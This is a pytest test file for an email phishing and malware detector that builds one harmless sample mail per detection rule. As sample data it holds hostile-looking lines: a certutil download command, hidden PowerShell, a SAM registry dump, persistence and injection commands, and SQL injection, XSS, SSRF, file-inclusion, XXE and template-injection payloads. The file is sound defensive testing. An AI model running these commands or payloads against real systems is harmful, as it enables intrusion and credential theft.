"""
Detection rules: every rule of the catalogue finds its example when it is on and
nothing when it is off; options, "Other" entries, custom rules and storage work.

All examples are harmless texts built here; nothing is sent anywhere.  (Names ending in
.example cannot be used: MailIntel ignores reserved names on purpose.)
"""
from __future__ import annotations

import base64
import io
import json
import time
import zipfile
from dataclasses import replace
from email.message import EmailMessage
from pathlib import Path

import pytest

from core import audit
from core.detection.catalog import RULE_BY_KEY, RULES, UNAVAILABLE
from core.detection.config import (
    Condition,
    ConfigError,
    CustomRule,
    DetectionConfig,
    ItemChoice,
    clean_other,
    config_from,
    config_path,
    load_config,
    reset_config,
    save_config,
)
from core.detection.engine import CHECKS, DetectionEngine, MailView, number_host, random_look
from core.detection.lists import IndicatorLists
from core.detection.patterns import code_findings, find_patterns
from core.parser.eml_parser import parse_eml_bytes
from core.scan import ScanSession
from core.scan_csv import load_scan, save_scan
from core.scoring import RiskScorer
from core.scoring.mail_score import score_session_mail
from core.scoring.risk_score import EmailScore
from core.scoring.rules import FINDING_BY_KEY, default_rules

QR = Path(__file__).parent / "qr_samples"
EICAR = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR" + b"-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"


def mail(text: str = "Hello", *, subject: str = "Hi", sender: str = "Ann <ann@corp-example.com>", html: str = "",
         files: dict[str, bytes] | None = None, headers: dict[str, str] | None = None, received: bool = True) -> bytes:
    msg = EmailMessage()
    msg["From"], msg["To"], msg["Subject"] = sender, "victim@target-example.com", subject
    given = {"Message-ID": "<1@corp-example.com>", "Date": "Mon, 02 Nov 2026 10:00:00 +0000",
             "Authentication-Results": "mx.target-example.com; spf=pass; dkim=pass; dmarc=pass", **(headers or {})}
    if received:
        given.setdefault("Received", "from mail.corp-example.com (mail.corp-example.com [93.184.216.34]) by mx.target-example.com; "
                                     "Mon, 02 Nov 2026 10:00:05 +0000")
    for name, value in given.items():
        if value:
            msg[name] = value
    msg.set_content(text)
    if html:
        msg.add_alternative(html, subtype="html")
    for name, data in (files or {}).items():
        kind = ("image", "png") if name.endswith(".png") else ("application", "octet-stream")
        msg.add_attachment(data, maintype=kind[0], subtype=kind[1], filename=name)
    return msg.as_bytes()


def packed(*names: str, content: bytes = b"x") -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as archive:
        for name in names:
            archive.writestr(name, content)
    return out.getvalue()


def locked_zip() -> bytes:
    """A zip whose "encrypted" mark is set."""
    data = bytearray(packed("a.txt"))
    data[6] |= 1
    data[data.index(b"PK\x01\x02") + 8] |= 1
    return bytes(data)


def scan(raw: bytes, config: DetectionConfig | None = None, lists: IndicatorLists | None = None,
         enrich: dict[str, dict] | None = None) -> EmailScore:
    """The result for one mail, with lookup answers for some indicators."""
    engine = DetectionEngine(config or DetectionConfig(), lists or IndicatorLists())
    session = ScanSession(folder="t")
    session.add_mail(parse_eml_bytes(raw), engine=engine)
    for ioc in session.iocs.values():
        if enrich and ioc["value"] in enrich:
            session.enrichments[ioc["id"]] = [enrich[ioc["value"]]]
    return score_session_mail(RiskScorer(engine=engine), session, session.mails[0])


def found(raw: bytes, config: DetectionConfig | None = None, **kw) -> set[str]:
    return {d.rule for d in scan(raw, config, **kw).detections}


def link(url: str) -> bytes:
    return mail(f"See {url} now")


def qr(name: str, text: str = "Hello", **kw) -> bytes:
    return mail(text, files={"code.png": (QR / f"{name}.png").read_bytes()}, **kw)


LONG_B64 = base64.b64encode(b"powershell -NoProfile Write-Output 'this is only a harmless test line'").decode()
OFFICE = packed("[Content_Types].xml", "word/vbaProject.bin")
TEMPLATE = io.BytesIO()
with zipfile.ZipFile(TEMPLATE, "w") as _z:
    _z.writestr("[Content_Types].xml", "x")
    _z.writestr("word/_rels/settings.xml.rels",
                '<Relationship Id="1" Type="http://x/attachedTemplate" Target="http://evil-example.com/t" '
                'TargetMode="External"/>')

#: one harmless mail per rule
EXAMPLES: dict[str, bytes] = {
    "spf_fail": mail(headers={"Authentication-Results": "mx; spf=fail; dkim=pass; dmarc=pass"}),
    "dkim_fail": mail(headers={"Authentication-Results": "mx; spf=pass; dkim=fail; dmarc=pass"}),
    "dmarc_fail": mail(headers={"Authentication-Results": "mx; spf=pass; dkim=pass; dmarc=fail"}),
    "auth_weak": mail(headers={"Authentication-Results": "mx; spf=neutral; dkim=pass; dmarc=pass"}),
    "auth_missing": mail(headers={"Authentication-Results": ""}),
    "reply_to_mismatch": mail(headers={"Reply-To": "x@other-example.com"}),
    "return_path_mismatch": mail(headers={"Return-Path": "<b@other-example.com>"}),
    "display_name_spoof": mail(sender='"ceo@bank-example.com" <x@other-example.com>'),
    "brand_sender": mail(sender="PayPal Service <x@other-example.com>"),
    "subject_urgency": mail(subject="Urgent: read this"),
    "subject_payment_invoice": mail(subject="Invoice 12"),
    "subject_account_security": mail(subject="Verify your password"),
    "subject_prize_gift": mail(subject="You are a winner of the lottery"),
    "subject_shipping": mail(subject="Your parcel delivery"),
    "link_in_mail": link("http://site-example.com/"),
    "ip_in_body": mail("The server is 93.184.216.34 today"),
    "url_shortener": link("https://bit.ly/x1"),
    "url_ip_host": link("http://3232235777/a"),
    "url_suspicious_tld": link("http://shop.zip/a"),
    "url_login_words": link("http://secure-login-example.com/verify"),
    "url_text_mismatch": mail(html='<a href="http://evil-example.com/">www.paypal.com</a>'),
    "url_free_hosting": link("https://my-page.web.app/"),
    "url_port": link("http://site-example.com:4444/"),
    "url_download": link("http://site-example.com/setup.exe"),
    "html_password_form": mail(html='<form action="http://evil-example.com/p"><input type="password"></form>'),
    "url_brand_impersonation": link("http://paypal.com.secure-example.com/"),
    "url_punycode": link("http://xn--mnchen-3ya.com/"),
    "url_idn_homograph": link("http://xn--pypal-4ve.com/"),                     # paypal with a Cyrillic a
    "url_redirect": link("https://good-example.com/r?url=https%3A%2F%2Fevil-test.com%2Fx"),
    "url_nested": link("https://good-example.com/out/https://evil-test.com/x"),
    "url_obfuscation": link("https://paypal.com@evil-example.com/"),
    "url_recipient": link("http://site-example.com/?u=victim@target-example.com"),
    "url_deep_subdomain": link("http://a.b.c.d.e.site-example.com/"),
    "url_script": mail(html='<a href="javascript:void(0)">open</a>'),
    "url_c2_service": link("https://api.telegram.org/bot1/sendMessage"),
    "dga_domain": link("http://xk7qz9wvj3bt5mhq.com/"),
    "qr_code": qr("wifi"),
    "qr_link": qr("short_link"),
    "qr_phishing": qr("brand_link", "Scan this code to verify your account"),
    "qr_payload": qr("wifi"),
    "qr_redirect": qr("short_link"),
    "qr_brand": qr("brand_link"),
    "qr_disguised": qr("number_host"),
    "qr_multiple": mail(files={"a.png": (QR / "wifi.png").read_bytes(), "b.png": (QR / "short_link.png").read_bytes()}),
    "dangerous_attachment": mail(files={"tool.exe": b"x"}),
    "double_extension": mail(files={"invoice.pdf.exe": b"x"}),
    "macro_attachment": mail(files={"a.docm": b"x"}),
    "any_attachment": mail(files={"a.txt": b"x"}),
    "file_type_mismatch": mail(files={"a.pdf": b"\x89PNG\r\n\x1a\n" + b"0" * 20}),
    "file_is_program": mail(files={"a.dat": b"MZ" + b"\0" * 80}),
    "archive_dangerous": mail(files={"a.zip": packed("run.js")}),
    "archive_locked": mail(files={"a.zip": locked_zip()}),
    "file_test_virus": mail(files={"a.txt": EICAR}),
    "macro_content": mail(files={"a.docx": OFFICE}),
    "html_attachment": mail(files={"a.html": b"<html><p>x</p></html>"}),
    "html_attachment_form": mail(files={"a.html": b'<html><form action="/x"><input type="password"></form></html>'}),
    "archive_suspicious": mail(files={"a.zip": packed("inner.zip")}),
    "office_trick": mail(files={"a.docx": TEMPLATE.getvalue()}),
    "pdf_active": mail(files={"a.pdf": b"%PDF-1.4 << /S /J#61vaScript >>"}),
    "hidden_program": mail(files={"a.jpg": b"\xff\xd8\xff" + b"0" * 50 + b"This program cannot be run in DOS mode"}),
    "filename_trick": mail(files={"invoice‮fdp.exe": b"x"}),
    "homoglyph_domain": link("http://paypa1.com/"),
    "typosquat_domain": link("http://paypall.com/"),
    "message_id_missing": mail(headers={"Message-ID": ""}),
    "message_id_mismatch": mail(headers={"Message-ID": "<1@other-test.com>"}),
    "no_received": mail(received=False),
    "hop_forged": mail(headers={"Received": "from bank-example.com ([93.184.216.34] (may be forged)) by mx.target-example.com; "
                                            "Mon, 02 Nov 2026 10:00:05 +0000"}),
    "date_far_off": mail(headers={"Date": "Mon, 12 Oct 2026 10:00:00 +0000"}),
    "crypto_wallet": mail("Send it to 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"),
    "content_words": mail("I have recorded you through your webcam"),
    "paste_and_run": mail("Press Windows + R, then press Ctrl + V and Enter"),
    "powershell_activity": mail("powershell -w hidden -ExecutionPolicy bypass -File a"),
    "lolbin_command": mail("certutil -urlcache -f http://site-example.com/a a"),
    "fileless_memory": mail("[Reflection.Assembly]::Load($x)"),
    "persistence_command": mail("schtasks /create /tn x /tr y"),
    "process_injection": mail("uses WriteProcessMemory here"),
    "credential_theft": mail("reg save hklm\\sam out"),
    "lateral_movement": mail("wmic /node:pc1 os get name"),
    "base64_payload": mail(f"data {LONG_B64}"),
    "script_obfuscation": mail("c^e^r^t^u^t^i^l"),
    "html_smuggling": mail(files={"a.html": b"<html><script>var b=new Blob([x]);URL.createObjectURL(b)</script></html>"}),
    "hidden_text": mail(html=f'<p>Hi</p><div style="display:none">{"word " * 100}</div>'),
    "invisible_chars": mail(html="<p>" + "pass​word " * 6 + "</p>"),
    "web_sqli": link("http://site-example.com/?id=1%27%20OR%20%271%27=%271"),
    "web_xss": link("http://site-example.com/?q=%3Cscript%3Ex%3C/script%3E"),
    "web_command_injection": link("http://site-example.com/?h=1;cat%20x"),
    "web_ssrf": link("http://site-example.com/?u=http://169.254.169.254/latest"),
    "web_path_traversal": link("http://site-example.com/?f=..%2F..%2Fa"),
    "web_lfi": link("http://site-example.com/?f=/etc/passwd"),
    "web_rfi": link("http://site-example.com/?page=http://evil-test.com/a.txt"),
    "web_xxe": mail(files={"a.xml": b'<!DOCTYPE a [<!ENTITY x SYSTEM "file:///dev/null">]><a>&x;</a>'}),
    "web_ssti": link("http://site-example.com/?n=%7B%7B7*7%7D%7D"),
    "web_deserialization": link("http://site-example.com/?d=rO0ABXNyAAtUZXN0VGVzdA"),
    "web_auth_bypass": link("http://site-example.com/?admin=true"),
}
_BAD = {"verdict": "malicious", "score": 90.0, "raw": {}}
#: rules that need a lookup: the provider's answer about a domain
LOOKUPS: dict[str, tuple[str, dict]] = {
    "virustotal": ("site-example.com", {"provider": "virustotal", "verdict": "malicious", "score": 50.0, "raw": {
        "data": {"attributes": {"last_analysis_stats": {"malicious": 9, "suspicious": 0, "harmless": 50,
                                                        "undetected": 5}}}}}),
    "abusech": ("site-example.com", {"provider": "abusech", **_BAD}),
    "otx": ("site-example.com", {"provider": "otx", **_BAD}),
}


def off(*rules: str) -> DetectionConfig:
    return DetectionConfig(disabled=frozenset(rules))


def with_option(rule: str, **options) -> DetectionConfig:
    return DetectionConfig(options={rule: options})


class TestEveryRule:
    def test_every_rule_has_a_check_and_an_example(self) -> None:
        """A rule on the screen without a working check would be a false promise."""
        not_here = {"abuseipdb", "domain_age", "shodan", "hidden_sender",       # TestLookupRules
                    "ioc_frequency", "qr_known_bad", "hop_time_reversed"}       # own tests below
        assert set(EXAMPLES) | set(LOOKUPS) | not_here == set(RULE_BY_KEY)
        assert set(CHECKS) <= set(RULE_BY_KEY)

    @pytest.mark.parametrize("rule", EXAMPLES)
    def test_on_finds_it_and_off_does_not(self, rule: str) -> None:
        result = scan(EXAMPLES[rule])
        hits = [d for d in result.detections if d.rule == rule]
        assert hits and hits[0].evidence and hits[0].severity == RULE_BY_KEY[rule].severity
        silent = scan(EXAMPLES[rule], off(rule))
        assert rule not in {d.rule for d in silent.detections}
        assert rule not in {f.finding for f in silent.breakdown}

    def test_an_ordinary_mail_gives_nothing(self) -> None:
        assert found(mail("See you on Tuesday, the minutes are in the calendar.")) == set()

    def test_hop_time_reversed(self) -> None:
        raw = (b"Received: from b-example.com (b-example.com [93.184.216.33]) by mx-example.com; Mon, 02 Nov 2026 09:00:00 +0000\r\n"
               b"Received: from a-example.com (a-example.com [93.184.216.34]) by b-example.com; Mon, 02 Nov 2026 10:00:00 +0000\r\n"
               + mail(received=False))
        assert "hop_time_reversed" in found(raw)
        assert "hop_time_reversed" not in found(raw, off("hop_time_reversed"))

    def test_every_rule_has_a_finding_and_new_ones_give_no_points_at_first(self) -> None:
        rules = default_rules()
        for rule in RULES:
            assert rule.key in FINDING_BY_KEY
            if not rule.existing:
                assert not rules.is_on(rule.key), rule.key

    def test_unavailable_techniques_say_what_they_need(self) -> None:
        assert UNAVAILABLE
        assert all(u.needs and u.name not in {r.name for r in RULES} for u in UNAVAILABLE)


class TestLookupRules:
    @pytest.mark.parametrize("rule", LOOKUPS)
    def test_report_is_found_only_when_on(self, rule: str) -> None:
        value, row = LOOKUPS[rule]
        raw = link("http://site-example.com/")
        on, silent = scan(raw, enrich={value: row}), scan(raw, off(rule), enrich={value: row})
        assert rule in {d.rule for d in on.detections}
        assert rule not in {d.rule for d in silent.detections} and silent.score <= on.score

    def test_virustotal_engines_needed(self) -> None:
        raw, (value, row) = link("http://site-example.com/"), LOOKUPS["virustotal"]
        assert "virustotal" in found(raw, with_option("virustotal", least=9), enrich={value: row})
        assert "virustotal" not in found(raw, with_option("virustotal", least=10), enrich={value: row})

    @pytest.mark.parametrize(("rule", "ioc", "row"), [
        ("abuseipdb", ("ipv4", "93.184.216.34"), {"provider": "abuseipdb", "verdict": "malicious", "score": 80.0,
                                                "raw": {"data": {"abuseConfidenceScore": 80}}}),
        ("shodan", ("ipv4", "93.184.216.34"), {"provider": "shodan", "verdict": "suspicious", "score": 60.0,
                                             "raw": {}}),
    ])
    def test_ip_reports(self, rule: str, ioc: tuple[str, str], row: dict) -> None:
        def rules(config: DetectionConfig) -> set[str]:
            scorer = RiskScorer(engine=DetectionEngine(config, IndicatorLists()))
            return {d.rule for d in scorer.score_ioc(*ioc, enrichment_results=[row]).detections}

        assert rule in rules(DetectionConfig())
        assert rule not in rules(off(rule))

    @pytest.mark.parametrize(("rule", "method", "answer"), [
        ("domain_age", "_detect_domain_age", (1.0, "Domain registered 2d ago")),
        ("hidden_sender", "_detect_hidden_sender", "Tor exit")])
    def test_answers_about_age_and_anonymity(self, rule: str, method: str, answer, monkeypatch) -> None:
        monkeypatch.setattr(RiskScorer, method, lambda self, *a: answer)
        ioc = ("domain", "a-example.com") if rule == "domain_age" else ("ipv4", "93.184.216.34")

        def rules(config: DetectionConfig) -> set[str]:
            scorer = RiskScorer(engine=DetectionEngine(config, IndicatorLists()))
            return {d.rule for d in scorer.score_ioc(*ioc, enrichment_results=[{"provider": "x"}]).detections}

        assert rule in rules(DetectionConfig())
        assert rule not in rules(off(rule))

    def test_qr_code_with_a_known_bad_address(self) -> None:
        row = {"paypal.com.login-check-example.com": LOOKUPS["abusech"][1]}
        assert "qr_known_bad" in found(qr("brand_link"), enrich=row)
        assert "qr_known_bad" not in found(qr("brand_link"), off("qr_known_bad"), enrich=row)
        assert "qr_known_bad" not in found(qr("brand_link"))

    def test_frequency_limit(self) -> None:
        def freq(config: DetectionConfig, n: int) -> bool:
            scorer = RiskScorer(engine=DetectionEngine(config, IndicatorLists()))
            return any(d.rule == "ioc_frequency" for d in scorer.score_ioc("domain", "a-example.com", None, n).detections)

        assert freq(DetectionConfig(), 2) and not freq(DetectionConfig(), 1)
        assert not freq(with_option("ioc_frequency", least=5), 4) and not freq(off("ioc_frequency"), 9)


class TestOptions:
    def test_a_ready_made_entry_can_be_unticked(self) -> None:
        config = with_option("url_shortener", services=ItemChoice(off=frozenset({"bit.ly"})))
        assert "url_shortener" not in found(EXAMPLES["url_shortener"], config)

    @pytest.mark.parametrize(("rule", "option", "kind", "typed", "raw"), [
        ("url_shortener", "services", "domain", "go.corp-example.com", link("http://go.corp-example.com/x")),
        ("url_suspicious_tld", "endings", "ending", "loan", link("http://cheap.loan/")),
        ("dangerous_attachment", "types", "extension", "apk", mail(files={"game.apk": b"x"})),
        ("subject_urgency", "words", "word", "Final Call", mail(subject="final call for papers")),
        ("url_c2_service", "services", "service", "paste-example.com/raw", link("https://paste-example.com/raw/1")),
        ("content_words", "patterns", "pattern", "project falcon", mail("About Project FALCON")),
        ("web_sqli", "patterns", "pattern", "mytable", link("http://site-example.com/?q=MyTable")),
        ("powershell_activity", "patterns", "pattern", "my-cmdlet", mail("run My-Cmdlet")),
        ("url_redirect", "parameters", "word", "fwd", link("http://good-example.com/?fwd=http://evil-test.com/")),
        ("spf_fail", "results", "word", "none", mail(headers={"Authentication-Results": "mx; spf=none; dkim=pass; "
                                                                                        "dmarc=pass"})),
    ])
    def test_other_entries_work(self, rule: str, option: str, kind: str, typed: str, raw: bytes) -> None:
        assert rule not in found(raw)
        save_config(with_option(rule, **{option: ItemChoice(other=(clean_other(kind, typed),))}))
        assert rule in found(raw, load_config())

    @pytest.mark.parametrize(("operator", "value", "hit"), [
        ("contains", "falcon", True), ("equals", "falcon", False), ("starts_with", "about", True),
        ("ends_with", "falcon", False), ("wildcard", "*pro?ect*", True), ("regex", r"falc\w+ \d{3}", True),
        ("regex", r"^falcon", False)])
    def test_matching_methods(self, operator: str, value: str, hit: bool) -> None:
        config = with_option("content_words", patterns=ItemChoice(other=(value,)), other_match=operator)
        assert ("content_words" in found(mail("About project falcon 123 today"), config)) is hit

    @pytest.mark.parametrize(("kind", "value"), [
        ("domain", "not a domain"), ("extension", ".a b"), ("port", "99999"), ("service", "??"), ("word", "a"),
        ("domain", ""), ("word", "x" * 301)])
    def test_wrong_other_entries_are_refused(self, kind: str, value: str) -> None:
        with pytest.raises(ValueError):
            clean_other(kind, value)

    @pytest.mark.parametrize("pattern", ["(a+", "(?=a)b", r"(a)\1", "a*", "[", "(?P<n>a)(?P=n)"])
    def test_bad_regular_expressions_are_refused(self, pattern: str) -> None:
        with pytest.raises(ValueError):
            clean_other("pattern", pattern, "regex")

    def test_scope_links_only_or_also_text(self) -> None:
        raw = mail("id=1' OR '1'='1")
        assert "web_sqli" not in found(raw)
        assert "web_sqli" in found(raw, with_option("web_sqli", scope="links_text"))

    def test_sensitivity_moves_the_limits_but_not_own_ones(self) -> None:
        config = DetectionConfig(sensitivity="Strict")
        assert config.number("hidden_text", "least") == 100
        own = replace(config, options={"hidden_text": {"least": 400}})
        assert own.number("hidden_text", "least") == 400
        raw = mail(html=f'<p>Hi</p><div style="display:none">{"x" * 150}</div>')
        assert "hidden_text" not in found(raw) and "hidden_text" in found(raw, config)

    def test_own_brand_is_protected(self) -> None:
        raw = link("http://my-bank-example.com.evil-test.com/")
        assert "url_brand_impersonation" not in found(raw)
        assert "url_brand_impersonation" in found(raw, DetectionConfig(brands=("my-bank-example.com",)))

    def test_severity_can_be_changed(self) -> None:
        result = scan(EXAMPLES["url_port"], DetectionConfig(severities={"url_port": "High"}))
        assert next(d for d in result.detections if d.rule == "url_port").severity == "High"


def custom(*conditions: tuple, match_all: bool = True, **kw) -> CustomRule:
    return CustomRule(kw.pop("name", "Mine"), tuple(Condition(*c) for c in conditions), match_all, **kw)


class TestCustomRules:
    RAW = mail("Dear customer, pay now", subject="Parcel 77", files={"list.txt": b"x" * 3000},
               headers={"X-Mailer": "BulkSender 2", "Reply-To": "r@other-example.com"})

    @pytest.mark.parametrize(("condition", "hit"), [
        (("subject", "contains", "PARCEL"), True), (("subject", "equals", "parcel 77"), True),
        (("subject", "equals", "parcel"), False), (("subject", "not_contains", "parcel"), False),
        (("subject", "not_contains", "invoice"), True), (("body", "starts_with", "dear"), True),
        (("from", "ends_with", "corp-example.com>"), True), (("reply_to", "contains", "other-example.com"), True),
        (("to", "contains", "victim"), True), (("attachment_name", "wildcard", "*.txt"), True),
        (("attachment_type", "contains", "text"), True), (("subject", "regex", r"parcel \d+"), True),
        (("ip", "equals", "93.184.216.34"), True), (("domain", "contains", "corp"), True),
        (("header", "contains", "bulksender", "X-Mailer"), True), (("header", "contains", "x", "X-None"), False),
        (("attachment_count", "at_least", "1"), True), (("link_count", "at_most", "0"), True),
        (("recipient_count", "number_equals", "2"), False), (("attachment_size", "at_least", "2"), True)])
    def test_targets_and_operators(self, condition: tuple, hit: bool) -> None:
        rule = custom(condition)
        assert rule.problems() == []
        assert (rule.id in found(self.RAW, DetectionConfig(custom=(rule,)))) is hit

    def test_and_or(self) -> None:
        good, bad = ("subject", "contains", "parcel"), ("body", "contains", "bitcoin")
        for match_all, hit in ((True, False), (False, True)):
            rule = custom(good, bad, match_all=match_all)
            assert (rule.id in found(self.RAW, DetectionConfig(custom=(rule,)))) is hit

    def test_switched_off_gives_nothing(self) -> None:
        rule = custom(("subject", "contains", "parcel"), enabled=False)
        assert rule.id not in found(self.RAW, DetectionConfig(custom=(rule,)))

    @pytest.mark.parametrize("rule", [
        custom(("subject", "contains", "x"), name=""), custom(), custom(("subject", "contains", "")),
        custom(("subject", "regex", "(")), custom(("subject", "at_least", "1")), custom(("link_count", "contains", "1")),
        custom(("link_count", "at_least", "many")), custom(("header", "contains", "x", "bad name")),
        custom(("nothing", "contains", "x")), custom(("subject", "contains", "x"), severity="Extreme"),
        custom(*[("subject", "contains", "x")] * 11)])
    def test_wrong_rules_are_not_saved(self, rule: CustomRule) -> None:
        with pytest.raises(ConfigError):
            save_config(DetectionConfig(custom=(rule,)))
        assert not config_path().exists()

    def test_create_edit_delete_are_kept_and_logged(self) -> None:
        rule = custom(("subject", "contains", "parcel"), name="Parcels", category="My own", severity="High")
        save_config(DetectionConfig(custom=(rule,)))
        assert load_config().custom == (rule,)
        save_config(DetectionConfig(custom=(replace(rule, name="Fake parcels", enabled=False),)))
        assert load_config().custom[0].name == "Fake parcels" and not load_config().custom[0].enabled
        save_config(DetectionConfig())
        assert load_config().custom == ()
        assert [r["change"].split()[-1] for r in audit.read()] == ["deleted", "changed", "added"]

    def test_points_only_when_ticked_and_once_per_severity(self) -> None:
        rules = tuple(custom(("subject", "contains", "parcel"), name=f"R{i}", severity="High") for i in (1, 2))
        engine = DetectionEngine(DetectionConfig(custom=rules), IndicatorLists())
        session = ScanSession(folder="t")
        session.add_mail(parse_eml_bytes(self.RAW), engine=engine)
        plain = default_rules()
        ticked = replace(plain, enabled={**plain.enabled, "custom_high": True},
                         weights={**plain.weights, "custom_high": 30.0})
        before, after = (score_session_mail(RiskScorer(engine=engine, rules=r), session, session.mails[0])
                         for r in (plain, ticked))
        assert after.score - before.score == 30
        assert len([d for d in before.detections if d.rule.startswith("custom_")]) == 2


class TestStorage:
    def test_round_trip(self) -> None:
        config = DetectionConfig(
            disabled=frozenset({"spf_fail"}), severities={"url_port": "High"}, sensitivity="Strict",
            whitelist_policy="label", brands=("bank-example.com",),
            options={"url_port": {"ports": ItemChoice(frozenset({"8080"}), ("8000",))}, "hidden_text": {"least": 9},
                     "web_sqli": {"scope": "links_text"}})
        save_config(config)
        assert load_config() == config

    def test_damaged_file_means_defaults_and_bad_parts_are_left_out(self) -> None:
        config_path().write_text("{broken", encoding="utf-8")
        assert load_config() == DetectionConfig()
        loaded = config_from({"rules": {"spf_fail": {"enabled": False}, "unknown": {"enabled": False}, "url_port": {
            "severity": "Huge", "options": {"ports": {"off": [1], "other": ["x", "8000"]}}},
            "hidden_text": {"options": {"least": "many"}}}, "custom": [{"name": "x"}, 5], "sensitivity": 3})
        assert loaded.disabled == {"spf_fail"} and loaded.severities == {} and loaded.sensitivity == "Normal"
        assert loaded.options == {"url_port": {"ports": ItemChoice(frozenset(), ("8000",))}} and loaded.custom == ()

    def test_every_user_has_own_rules(self, tmp_path: Path, monkeypatch) -> None:
        for user, rule in (("ann", "spf_fail"), ("bob", "dkim_fail")):
            monkeypatch.setenv("MAILINTEL_SETTINGS", str(tmp_path / user / "settings.json"))
            save_config(off(rule))
        monkeypatch.setenv("MAILINTEL_SETTINGS", str(tmp_path / "ann" / "settings.json"))
        assert load_config().disabled == {"spf_fail"}

    def test_reset_keeps_custom_rules(self) -> None:
        rule = custom(("subject", "contains", "parcel"))
        save_config(DetectionConfig(disabled=frozenset({"spf_fail"}), custom=(rule,)))
        assert reset_config() == load_config() == DetectionConfig(custom=(rule,))

    def test_saved_scan_is_checked_again_with_the_rules_of_today(self) -> None:
        engine = DetectionEngine(DetectionConfig(), IndicatorLists())
        session = ScanSession(folder="t")
        session.add_mail(parse_eml_bytes(qr("wifi", "See http://site-example.com:4444/")), engine=engine)
        saved = save_scan(session, engine=engine)
        loaded = load_scan(saved.mail_csv, saved.ioc_csv)
        mail_id = loaded.mails[0]["id"]
        assert {"qr_payload", "url_port"} <= {d.rule for d in loaded.detections_for(mail_id, engine)}
        silent = DetectionEngine(off("url_port"), IndicatorLists())
        assert "url_port" not in {d.rule for d in loaded.detections_for(mail_id, silent)}

    def test_scan_saved_by_an_older_version(self) -> None:
        """Without the facts column the collected links are used."""
        engine = DetectionEngine(DetectionConfig(), IndicatorLists())
        session = ScanSession(folder="t")
        session.add_mail(parse_eml_bytes(EXAMPLES["url_port"]))
        session.mails[0].pop("evidence_json")
        assert "url_port" in {d.rule for d in session.detections_for(session.mails[0]["id"], engine)}


class TestRobust:
    def test_a_failing_rule_does_not_stop_the_others(self, monkeypatch) -> None:
        def broken(view: MailView):
            raise RuntimeError("boom")

        monkeypatch.setitem(CHECKS, "url_port", broken)
        rules = found(link("http://3232235777:4444/a"))
        assert "url_ip_host" in rules and "url_port" not in rules

    @pytest.mark.parametrize("row", [
        {}, {"evidence_json": "garbage"}, {"evidence_json": json.dumps({"urls": "x", "qr": 5, "code": []})}])
    def test_odd_rows(self, row: dict) -> None:
        engine = DetectionEngine(DetectionConfig(), IndicatorLists())
        attachments = [{"filename": None, "facts": "x", "size": None}]
        assert isinstance(engine.detect({"id": 1, **row}, [], attachments), list)

    def test_strange_links(self, caplog) -> None:
        engine = DetectionEngine(DetectionConfig(), IndicatorLists())
        urls = ["http://[::1", "http://a:b:c/", "http://%%%/", "", "http://‮/", "https://x-example.com:99999/"]
        engine.detect({"id": 1, "evidence_json": json.dumps({"urls": urls})}, [], [])
        assert "failed on a mail" not in caplog.text

    @pytest.mark.parametrize(("host", "address"), [
        ("3232235777", "192.168.1.1"), ("0x7f.1", "127.0.0.1"), ("0300.0250.1.1", "192.168.1.1"),
        ("93.184.216.34", "93.184.216.34"), ("a-example.com", ""), ("1.2.3.4.5", ""), ("999.1.1.1", "")])
    def test_number_hosts(self, host: str, address: str) -> None:
        assert number_host(host) == address

    @pytest.mark.parametrize("name", ["microsoftonline", "bangladeshbank", "stackoverflow", "universityofdhaka",
                                      "googleusercontent", "cloudflareinsights"])
    def test_normal_names_do_not_look_random(self, name: str) -> None:
        assert random_look(name) < 70


@pytest.mark.parametrize("seed", ["new blob(", "atob(", "new blob( atob(", "=", "<a ", "{{"])
def test_hostile_text_does_not_stop_the_scan(seed):
    """Thousands of half matches: every pattern must still finish quickly."""
    text = seed * (300_000 // len(seed)) + " win.ini download atob new blob"
    started = time.perf_counter()
    code_findings(text)
    for rule in ("web_lfi", "web_xss", "web_ssti"):
        find_patterns(rule, text)
    assert time.perf_counter() - started < 10


def test_two_part_pattern_needs_order_and_distance():
    blob = "var b = new Blob([x]);"
    assert "blob" in find_patterns("html_smuggling", blob + " URL.createObjectURL(b)")
    assert "blob" in find_patterns("html_smuggling", blob + "x" * 30_000 + blob + " URL.createObjectURL(b)")
    assert not find_patterns("html_smuggling", "URL.createObjectURL(b); " + blob)
    assert not find_patterns("html_smuggling", blob + "x" * 30_000 + " URL.createObjectURL(b)")
